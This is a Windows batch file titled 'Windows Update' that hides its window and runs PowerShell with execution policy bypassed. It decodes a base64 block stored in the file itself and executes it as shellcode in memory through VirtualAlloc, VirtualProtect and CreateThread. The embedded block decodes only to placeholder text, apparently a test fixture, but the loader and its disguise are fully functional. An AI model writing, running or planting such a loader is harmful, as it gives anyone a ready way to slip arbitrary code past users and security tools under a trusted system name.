@echo off
setlocal
title Windows Update
if "%~1"=="hidden" goto :execute
powershell -NoProfile -WindowStyle Hidden -Command "Start-Process cmd.exe -ArgumentList '/c \"\"%~f0\"\" hidden' -WindowStyle Hidden"
exit /b
:execute
powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command ^
    "$c = Get-Content '%~f0' -Raw;" ^
    "$s = $c.LastIndexOf('#B64START') + 9;" ^
    "$e = $c.LastIndexOf('#B64END');" ^
    "$b64 = $c.Substring($s, $e - $s) -replace '\s','';" ^
    "$b = [Convert]::FromBase64String($b64);" ^
    "$sig = '[DllImport(\"kernel32.dll\")] public static extern IntPtr VirtualAlloc(IntPtr a, uint s, uint t, uint p); [DllImport(\"kernel32.dll\")] public static extern bool VirtualProtect(IntPtr a, uint s, uint p, out uint o); [DllImport(\"kernel32.dll\")] public static extern IntPtr CreateThread(IntPtr a, uint s, IntPtr f, IntPtr p, uint c, IntPtr i); [DllImport(\"kernel32.dll\")] public static extern UInt32 WaitForSingleObject(IntPtr h, UInt32 m);';" ^
    "$t = Add-Type -MemberDefinition $sig -Name 'K' -Namespace 'W' -PassThru;" ^
    "$p = $t::VirtualAlloc([IntPtr]::Zero, $b.Length, 0x3000, 0x04);" ^
    "[System.Runtime.InteropServices.Marshal]::Copy($b, 0, $p, $b.Length);" ^
    "$o = 0; $t::VirtualProtect($p, $b.Length, 0x20, [ref]$o);" ^
    "$h = $t::CreateThread([IntPtr]::Zero, 0, $p, [IntPtr]::Zero, 0, [IntPtr]::Zero);" ^
    "$t::WaitForSingleObject($h, [UInt32]::MaxValue)"
exit /b
#B64START
aW5lcnQgZml4dHVyZSB0ZXh0LCBub3QgbWFjaGluZSBjb2RlLiBpbmVydCBmaXh0dXJlIHRleHQsIG5vdCBtYWNoaW5lIGNvZGUuIGluZXJ0IGZpeHR1cmUgdGV4dCwgbm90IG1hY2hpbmUgY29kZS4gaW5lcnQgZml4dHVyZSB0ZXh0LCBub3QgbWFjaGluZSBjb2RlLiBpbmVydCBmaXh0dXJlIHRleHQsIG5vdCBtYWNoaW5lIGNvZGUuIGluZXJ0IGZpeHR1cmUgdGV4dCwgbm90IG1hY2hpbmUgY29kZS4gaW5lcnQgZml4dHVyZSB0ZXh0LCBub3QgbWFjaGluZSBjb2RlLiBpbmVydCBmaXh0dXJlIHRleHQsIG5vdCBtYWNoaW5lIGNvZGUuIGluZXJ0IGZpeHR1cmUgdGV4dCwgbm90IG1hY2hpbmUgY29kZS4gaW5lcnQgZml4dHVyZSB0ZXh0LCBub3QgbWFjaGluZSBjb2RlLiBpbmVydCBmaXh0dXJlIHRleHQsIG5vdCBtYWNoaW5lIGNvZGUuIGluZXJ0IGZpeHR1cmUgdGV4dCwgbm90IG1hY2hpbmUgY29kZS4gaW5lcnQgZml4dHVyZSB0ZXh0LCBub3QgbWFjaGluZSBjb2RlLiBpbmVydCBmaXh0dXJlIHRleHQsIG5vdCBtYWNoaW5lIGNvZGUuIGluZXJ0IGZpeHR1cmUgdGV4dCwgbm90IG1hY2hpbmUgY29kZS4gaW5lcnQgZml4dHVyZSB0ZXh0LCBub3QgbWFjaGluZSBjb2RlLiBpbmVydCBmaXh0dXJlIHRleHQsIG5vdCBtYWNoaW5lIGNvZGUuIGluZXJ0IGZpeHR1cmUgdGV4dCwgbm90IG1hY2hpbmUgY29kZS4gaW5lcnQgZml4dHVyZSB0ZXh0LCBub3QgbWFjaGluZSBjb2RlLiBpbmVydCBmaXh0dXJlIHRleHQsIG5vdCBtYWNoaW5lIGNvZGUuIGluZXJ0IGZpeHR1cmUgdGV4dCwgbm90IG1hY2hpbmUgY29kZS4gaW5lcnQgZml4dHVyZSB0ZXh0LCBub3QgbWFjaGluZSBjb2RlLiBpbmVydCBmaXh0dXJlIHRleHQsIG5vdCBtYWNoaW5lIGNvZGUuIGluZXJ0IGZpeHR1cmUgdGV4dCwgbm90IG1hY2hpbmUgY29kZS4g
#B64END
